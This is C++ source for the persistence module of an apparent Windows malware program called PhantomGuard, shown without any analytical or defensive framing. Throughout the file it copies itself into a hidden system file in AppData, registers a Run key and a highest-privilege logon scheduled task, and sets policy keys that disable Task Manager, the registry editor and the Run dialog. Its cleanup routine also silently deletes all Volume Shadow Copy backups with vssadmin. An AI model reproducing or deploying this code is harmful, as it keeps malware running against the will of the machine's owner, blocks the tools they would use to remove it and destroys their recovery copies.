#include "persistence.h"
#include <shlobj.h>
#include <string>

void CopySelfToAppData() {
    char appdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    std::string dest = std::string(appdata) + APPDATA_PATH;

    char exePath[MAX_PATH];
    GetModuleFileNameA(nullptr, exePath, MAX_PATH);
    CopyFileA(exePath, dest.c_str(), FALSE);
}

void SetHiddenSystem() {
    char appdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    std::string path = std::string(appdata) + APPDATA_PATH;
    SetFileAttributesA(path.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
}

void AddToRegistry() {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, REG_KEY, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        char appdata[MAX_PATH];
        SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
        std::string value = std::string(appdata) + APPDATA_PATH;
        RegSetValueExA(hKey, REG_VALUE, 0, REG_SZ, reinterpret_cast<const BYTE*>(value.c_str()), static_cast<DWORD>(value.size() + 1));
        RegCloseKey(hKey);
    }

    HKEY hPolicy;
    DWORD val = 1;
    RegCreateKeyExA(HKEY_CURRENT_USER, DISABLE_TASKMGR, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &hPolicy, nullptr);
    RegSetValueExA(hPolicy, nullptr, 0, REG_DWORD, reinterpret_cast<const BYTE*>(&val), sizeof(val));
    RegCloseKey(hPolicy);

    RegCreateKeyExA(HKEY_CURRENT_USER, DISABLE_REGTOOLS, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &hPolicy, nullptr);
    RegSetValueExA(hPolicy, nullptr, 0, REG_DWORD, reinterpret_cast<const BYTE*>(&val), sizeof(val));
    RegCloseKey(hPolicy);

    RegCreateKeyExA(HKEY_CURRENT_USER, NO_RUN, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &hPolicy, nullptr);
    RegSetValueExA(hPolicy, nullptr, 0, REG_DWORD, reinterpret_cast<const BYTE*>(&val), sizeof(val));
    RegCloseKey(hPolicy);
}

void CreateScheduledTask() {
    system("schtasks /delete /tn PhantomGuardTask /f >nul 2>&1");
    system("schtasks /create /tn \"PhantomGuardTask\" /tr \"\"%APPDATA%\\phantomguard.exe\"\" /sc onlogon /rl highest /f >nul 2>&1");
}

void RemoveAllPersistence() {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, REG_KEY, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueA(hKey, REG_VALUE);
        RegCloseKey(hKey);
    }
    RegDeleteKeyA(HKEY_CURRENT_USER, DISABLE_TASKMGR);
    RegDeleteKeyA(HKEY_CURRENT_USER, DISABLE_REGTOOLS);
    RegDeleteKeyA(HKEY_CURRENT_USER, NO_RUN);

    char appdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    std::string path = std::string(appdata) + APPDATA_PATH;
    DeleteFileA(path.c_str());

    system("schtasks /delete /tn PhantomGuardTask /f >nul 2>&1");
    system("vssadmin delete shadows /all /quiet >nul 2>&1");
}
